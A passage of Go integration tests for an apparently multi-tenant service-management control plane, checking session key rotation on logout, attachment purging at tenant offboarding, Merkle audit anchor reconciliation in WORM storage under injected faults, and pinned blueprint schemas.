		t.Fatalf("expected UpdateWorkItem.custom_fields_json on SERVICE_ORDER to fail CodeFailedPrecondition, got %v", err)
	}

	// 5. Deterministic KMS+Nonce IssueBrowserCacheSessionKey & POST /auth/logout rotation
	k1, err := syncAstrid.IssueBrowserCacheSessionKey(ctx, connect.NewRequest(&v1.IssueBrowserCacheSessionKeyRequest{
		BrowserDeviceFingerprint: "tab-1",
	}))
	if err != nil {
		t.Fatalf("IssueBrowserCacheSessionKey(tab-1): %v", err)
	}
	k2, err := syncAstrid.IssueBrowserCacheSessionKey(ctx, connect.NewRequest(&v1.IssueBrowserCacheSessionKeyRequest{
		BrowserDeviceFingerprint: "tab-2",
	}))
	if err != nil {
		t.Fatalf("IssueBrowserCacheSessionKey(tab-2): %v", err)
	}
	if !bytes.Equal(k1.Msg.Aes256GcmKeyMaterial, k2.Msg.Aes256GcmKeyMaterial) {
		t.Fatal("expected Tab 1 and Tab 2 for the same actor to receive identical derived AES-256-GCM session key")
	}
	logoutReq, _ := http.NewRequestWithContext(ctx, http.MethodPost, httpSrv.URL+"/auth/logout", nil)
	logoutReq.Header.Set("Authorization", astridHdr.Get("Authorization"))
	logoutResp, err := httpSrv.Client().Do(logoutReq)
	if err != nil || logoutResp.StatusCode != http.StatusOK {
		t.Fatalf("POST /auth/logout failed: err=%v resp=%v", err, logoutResp)
	}
	_ = logoutResp.Body.Close()

	k3, err := syncAstrid.IssueBrowserCacheSessionKey(ctx, connect.NewRequest(&v1.IssueBrowserCacheSessionKeyRequest{
		BrowserDeviceFingerprint: "tab-after-logout",
	}))
	if err != nil {
		t.Fatalf("IssueBrowserCacheSessionKey(after-logout): %v", err)
	}
	if bytes.Equal(k1.Msg.Aes256GcmKeyMaterial, k3.Msg.Aes256GcmKeyMaterial) {
		t.Fatal("expected POST /auth/logout to rotate subject cache nonce and invalidate previous AES-256-GCM key")
	}

	// 6. ShredTenant (InitiateTenantOffboarding) purges S3 attachment prefix!
	shredTenantRes, err := partyAstrid.CreateTenant(ctx, connect.NewRequest(&v1.CreateTenantRequest{
		Slug:        "ephemeral-shred-bank",
		DisplayName: "Ephemeral Shred Bank",
	}))
	if err != nil {
		t.Fatalf("CreateTenant: %v", err)
	}
	shredTID := shredTenantRes.Msg.Tenant.Id
	shredWI, err := opsAstrid.CreateWorkItem(ctx, connect.NewRequest(&v1.CreateWorkItemRequest{
		TenantId: shredTID,
		Kind:     v1.WorkItemKind_WORK_ITEM_KIND_TROUBLE_TICKET,
		Title:    "Offboarding Ticket With S3 Attachment",
	}))
	if err != nil {
		t.Fatalf("CreateWorkItem(shredTID): %v", err)
	}
	shredUp, err := opsAstrid.CreateAttachmentUploadUrl(ctx, connect.NewRequest(&v1.CreateAttachmentUploadUrlRequest{
		TenantId:     shredTID,
		WorkItemId:   shredWI.Msg.WorkItem.Id,
		Visibility:   v1.VisibilityTier_VISIBILITY_TIER_TENANT_INTERNAL,
		Filename:     "offboard-evidence.txt",
		ContentType:  "text/plain",
		ByteSize:     int64(len(logBytes)),
		Sha256Digest: logHex,
	}))
	if err != nil {
		t.Fatalf("CreateAttachmentUploadUrl(shredTID): %v", err)
	}
	putReq3, _ := http.NewRequestWithContext(ctx, http.MethodPut, shredUp.Msg.PresignedPutUrl, bytes.NewReader(logBytes))
	putReq3.Header.Set("Content-Type", "text/plain")
	putReq3.Header.Set("X-Amz-Content-Sha256", logHex)
	if resp, dErr := httpSrv.Client().Do(putReq3); dErr == nil && resp != nil {
		_ = resp.Body.Close()
	}
	if _, err := opsAstrid.ConfirmAttachmentUpload(ctx, connect.NewRequest(&v1.ConfirmAttachmentUploadRequest{
		TenantId:     shredTID,
		AttachmentId: shredUp.Msg.AttachmentId,
	})); err != nil {
		t.Fatalf("ConfirmAttachmentUpload(shredTID): %v", err)
	}
	objsBefore, _ := st.ObjectStore.ListObjects(ctx, st.ObjectStore.AttachmentsBucket(), "tenants/"+shredTID+"/attachments/")
	if len(objsBefore) != 1 {
		t.Fatalf("expected 1 S3 attachment before ShredTenant, got %d", len(objsBefore))
	}
	if _, err := partyAstrid.InitiateTenantOffboarding(ctx, connect.NewRequest(&v1.InitiateTenantOffboardingRequest{
		TenantId:               shredTID,
		ExpectedVersion:        shredTenantRes.Msg.Tenant.Version,
		ShredOpenbaoTransitKek: true,
	})); err != nil && !errors.Is(err, context.Canceled) {
		t.Fatalf("InitiateTenantOffboarding: %v", err)
	}
	objsAfter, _ := st.ObjectStore.ListObjects(ctx, st.ObjectStore.AttachmentsBucket(), "tenants/"+shredTID+"/attachments/")
	if len(objsAfter) != 0 {
		t.Fatalf("expected 0 S3 attachments remaining after ShredTenant, got %d", len(objsAfter))
	}
}

type faultInjectingWORMStore struct {
	storage.ObjectStore
	listErr error
	getErr  error
}

func (f *faultInjectingWORMStore) ListWORMObjects(ctx context.Context, prefix string) ([]storage.ObjectSummary, error) {
	if f.listErr != nil {
		return nil, f.listErr
	}
	return f.ObjectStore.ListWORMObjects(ctx, prefix)
}

func (f *faultInjectingWORMStore) GetWORMObject(ctx context.Context, uri string) ([]byte, storage.ObjectMeta, error) {
	if f.getErr != nil {
		return nil, storage.ObjectMeta{}, f.getErr
	}
	return f.ObjectStore.GetWORMObject(ctx, uri)
}

func TestMerkleWORMReconciliationStorageUnavailabilityConcurrentBoundaryAndPinnedBlueprints(t *testing.T) {
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()

	st, err := NewState(ctx)
	if err != nil {
		t.Fatalf("NewState: %v", err)
	}
	defer st.Close(ctx)

	cp := NewControlPlaneServer(st)
	httpSrv := httptest.NewServer(cp.Handler())
	defer httpSrv.Close()

	withHdr := func(h http.Header) connect.ClientOption {
		return connect.WithInterceptors(testHeaderInterceptor{hdr: h})
	}
	astridHdr := mintTestBearerHeader(t, st, id.DemoActorAstridID, "msp_lead", "")
	auditClient := openmspv1connect.NewAuditServiceClient(httpSrv.Client(), httpSrv.URL, withHdr(astridHdr))

	// 1. B19: Pre-upload a valid WORM bundle (simulating crash right after S3 PutWORMObject before DB finalization),
	//    then verify SealTenantMerkleAnchorContext reconciles & reuses the immutable WORM object cleanly!
	tid := id.DemoTenantOsloLogisticsID
	st.mu.Lock()
	st.appendAuditLocked(tid, CallerPrincipal{SubjectID: id.DemoActorAstridID, Role: "msp_lead"}, "test.b19.entry", "openmsp://test/1", map[string]any{"k": "v"})
	var lastAnchored int64
	for _, a := range st.merkleAnchors[tid] {
		if a.ToSeq > lastAnchored {
			lastAnchored = a.ToSeq
		}
	}
	st.mu.Unlock()

	unanchored := st.AuditLedger.List(tid, lastAnchored+1, 0)
	if len(unanchored) == 0 {
		t.Fatal("expected unanchored audit entries for B19 reconciliation test")
	}
	hashes := make([]string, len(unanchored))
	for i, e := range unanchored {
		hashes[i] = e.EntryHash
	}
	fromSeq, toSeq := unanchored[0].TenantSeq, unanchored[len(unanchored)-1].TenantSeq
	rootHex, err := audit.ComputeMerkleRoot(hashes)
	if err != nil {
		t.Fatalf("ComputeMerkleRoot: %v", err)
	}
	sig, err := st.signMerkleRootFrame(ctx, tid, fromSeq, toSeq, rootHex)
	if err != nil {
		t.Fatalf("signMerkleRootFrame: %v", err)
	}
	preBundle := audit.WORMMerkleBundle{
		SchemaVersion:     audit.WORMMerkleBundleSchemaV1,
		TenantID:          tid,
		FromSeq:           fromSeq,
		ToSeq:             toSeq,
		LeafEntryHashes:   hashes,
		MerkleRootSHA256:  rootHex,
		OpenBaoTransitSig: sig,
		AnchoredAtRFC3339: time.UnixMicro(unanchored[len(unanchored)-1].OccurredEpochUS).UTC().Format(time.RFC3339),
	}
	preBytes, _, err := audit.MarshalCanonicalWORMBundle(preBundle)
	if err != nil {
		t.Fatalf("MarshalCanonicalWORMBundle: %v", err)
	}
	wormKey := expectedWORMMerkleKey(tid, fromSeq, toSeq, rootHex)
	if _, err := st.ObjectStore.PutWORMObject(ctx, wormKey, preBytes, "application/json", time.Now().UTC().Add(24*time.Hour)); err != nil {
		t.Fatalf("pre-upload WORM object: %v", err)
	}

	reconciled, nonePending, err := st.SealTenantMerkleAnchorContext(ctx, tid, 256)
	if err != nil || nonePending || reconciled == nil || reconciled.FromSeq != fromSeq || reconciled.ToSeq != toSeq {
		t.Fatalf("B19: expected SealTenantMerkleAnchorContext to reconcile pre-uploaded WORM object without ErrWORMImmutable, got anchor=%+v none=%v err=%v", reconciled, nonePending, err)
	}

	// 2. B01: SealMerkleAnchor idempotency conflict (same IdempotencyKey with different MaxBatchEntries -> CodeAlreadyExists)
	if _, err := auditClient.SealMerkleAnchor(ctx, connect.NewRequest(&v1.SealMerkleAnchorRequest{
		TenantId:        tid,
		IdempotencyKey:  "b01-seal-conflict",
		MaxBatchEntries: 10,
	})); err != nil {
		t.Fatalf("SealMerkleAnchor(1): %v", err)
	}
	if _, err := auditClient.SealMerkleAnchor(ctx, connect.NewRequest(&v1.SealMerkleAnchorRequest{
		TenantId:        tid,
		IdempotencyKey:  "b01-seal-conflict",
		MaxBatchEntries: 25,
	})); connect.CodeOf(err) != connect.CodeAlreadyExists {
		t.Fatalf("B01: expected CodeAlreadyExists when reusing IdempotencyKey with different payload, got %v", err)
	}

	// 3. B20: Concurrent seal advancing past caller's earlier snapshotHashes MUST reconcile cleanly (NOT report false corruption!)
	allBefore := st.AuditLedger.List(tid, 1, 0)
	staleSnapshotHashes := make([]string, len(allBefore))
	for i, e := range allBefore {
		staleSnapshotHashes[i] = e.EntryHash
	}
	// Append + concurrently seal another entry AFTER staleSnapshotHashes was captured!
	st.mu.Lock()
	st.appendAuditLocked(tid, CallerPrincipal{SubjectID: id.DemoActorAstridID, Role: "msp_lead"}, "test.b20.concurrent", "openmsp://test/2", map[string]any{"k": "v2"})
	st.mu.Unlock()
	if _, _, sErr := st.SealTenantMerkleAnchorContext(ctx, tid, 256); sErr != nil {
		t.Fatalf("concurrent SealTenantMerkleAnchorContext: %v", sErr)
	}
	verified, count, badID, vErr := st.VerifyTenantWORMAnchorsWithSnapshotContext(ctx, postgres.SessionContext{}, tid, staleSnapshotHashes)
	if vErr != nil || !verified || badID != 0 || count < 2 {
		t.Fatalf("B20: expected concurrent seal boundary to reconcile cleanly, got verified=%v count=%d badID=%d err=%v", verified, count, badID, vErr)
	}

	// 4. B20: Transient WORM S3 list/get timeout MUST return wrapped ErrWORMStorageUnavailable (NOT verified=false, err=nil!)
	origStore := st.ObjectStore
	st.ObjectStore = &faultInjectingWORMStore{
		ObjectStore: origStore,
		getErr:      context.DeadlineExceeded,
	}
	verifiedGet, _, _, getErr := st.VerifyTenantWORMAnchorsContext(ctx, postgres.SessionContext{}, tid)
	if verifiedGet || !errors.Is(getErr, ErrWORMStorageUnavailable) {
		t.Fatalf("B20: expected GetWORMObject timeout to return wrapped ErrWORMStorageUnavailable, got verified=%v err=%v", verifiedGet, getErr)
	}
	if _, pErr := auditClient.GetMerkleProof(ctx, connect.NewRequest(&v1.GetMerkleProofRequest{
		TenantId:  tid,
		TenantSeq: reconciled.ToSeq,
	})); connect.CodeOf(pErr) != connect.CodeUnavailable {
		t.Fatalf("B20: expected GetMerkleProof under S3 timeout to return CodeUnavailable, got %v", pErr)
	}

	st.ObjectStore = &faultInjectingWORMStore{
		ObjectStore: origStore,
		listErr:     errors.New("s3 503 service unavailable"),
	}
	verifiedList, _, _, listErr := st.VerifyTenantWORMAnchorsContext(ctx, postgres.SessionContext{}, tid)
	if verifiedList || !errors.Is(listErr, ErrWORMStorageUnavailable) {
		t.Fatalf("B20: expected ListWORMObjects 503 to return wrapped ErrWORMStorageUnavailable, got verified=%v err=%v", verifiedList, listErr)
	}
	st.ObjectStore = origStore

	// 5. B07: Pinned blueprint schema & transition guard MUST govern existing tickets even after newer stricter minor/override releases!
	baseReq := &v1.CreateWorkItemRequest{
		TenantId:         id.DemoTenantFjordBankID,
		Kind:             v1.WorkItemKind_WORK_ITEM_KIND_TROUBLE_TICKET,
		Title:            "B07 Pinned Ticket",
		BlueprintId:      id.DemoBlueprintK8sNamespaceID,
		CustomFieldsJson: `{"namespace_slug":"fb-pinned","environment":"staging","cpu_quota_cores":8,"cost_center":"CC-200"}`,
	}
	st.mu.Lock()
	_, _, _, _, pinnedSchema, pinErr := cp.validateAndEvaluateWorkItemBlueprintsWithPin(ctx, postgres.SessionContext{}, baseReq, 2, false)
	if pinErr != nil || pinnedSchema == nil || len(pinnedSchema.PinnedEffectiveSchemaJSON) == 0 {
		st.mu.Unlock()
		t.Fatalf("B07: validateAndEvaluateWorkItemBlueprintsWithPin failed: pinned=%+v err=%v", pinnedSchema, pinErr)
	}
	pinnedWI := &v1.WorkItem{
		Id:               id.NewV7(),
		TenantId:         id.DemoTenantFjordBankID,
		Kind:             v1.WorkItemKind_WORK_ITEM_KIND_TROUBLE_TICKET,
		LifecycleState:   "RESOLVED",
		BlueprintId:      baseReq.BlueprintId,
		CustomFieldsJson: baseReq.CustomFieldsJson,
	}
	st.workItemPinnedSchemas[pinnedWI.Id] = pinnedSchema

	// Now publish a stricter tenant override (`cpu_quota_cores <= 4` and block CLOSED transition!)
	st.overrides[overrideKey(id.DemoTenantFjordBankID, "k8s.namespace.provision", 1)] = &v1.TenantBlueprintOverride{
		Id:                     id.NewV7(),
		TenantId:               id.DemoTenantFjordBankID,
		BlueprintKey:           "k8s.namespace.provision",
		CompatibleMajorVersion: 1,
		OverrideVersion:        2,
		Enabled:                true,
		SchemaSubtypePatchJson: `{"properties":{"cpu_quota_cores":{"type":"integer","minimum":1,"maximum":4}}}`,
		CelGuardExtensions: &v1.BlueprintCelRules{
			TransitionGuardExpr: `to_state != "CLOSED"`,
		},
	}

	// Editing the pre-existing pinned ticket with cpu_quota_cores=8 and closing it MUST still succeed under its pinned rules!
	if _, err := cp.validateWorkItemPayloadWithPinnedSchema(ctx, postgres.SessionContext{}, pinnedWI, `{"namespace_slug":"fb-pinned-2","environment":"staging","cpu_quota_cores":8,"cost_center":"CC-200"}`); err != nil {
		st.mu.Unlock()
		t.Fatalf("B07: expected pinned ticket payload edit (cpu=8) to honor creation-time pinned schema, got %v", err)
	}
	if err := cp.evaluateWorkItemTransitionGuardWithPinnedSchema(ctx, postgres.SessionContext{}, pinnedWI, "CLOSED"); err != nil {
		st.mu.Unlock()
		t.Fatalf("B07: expected pinned ticket CLOSED transition to honor creation-time pinned guard, got %v", err)
	}
	st.mu.Unlock()
}
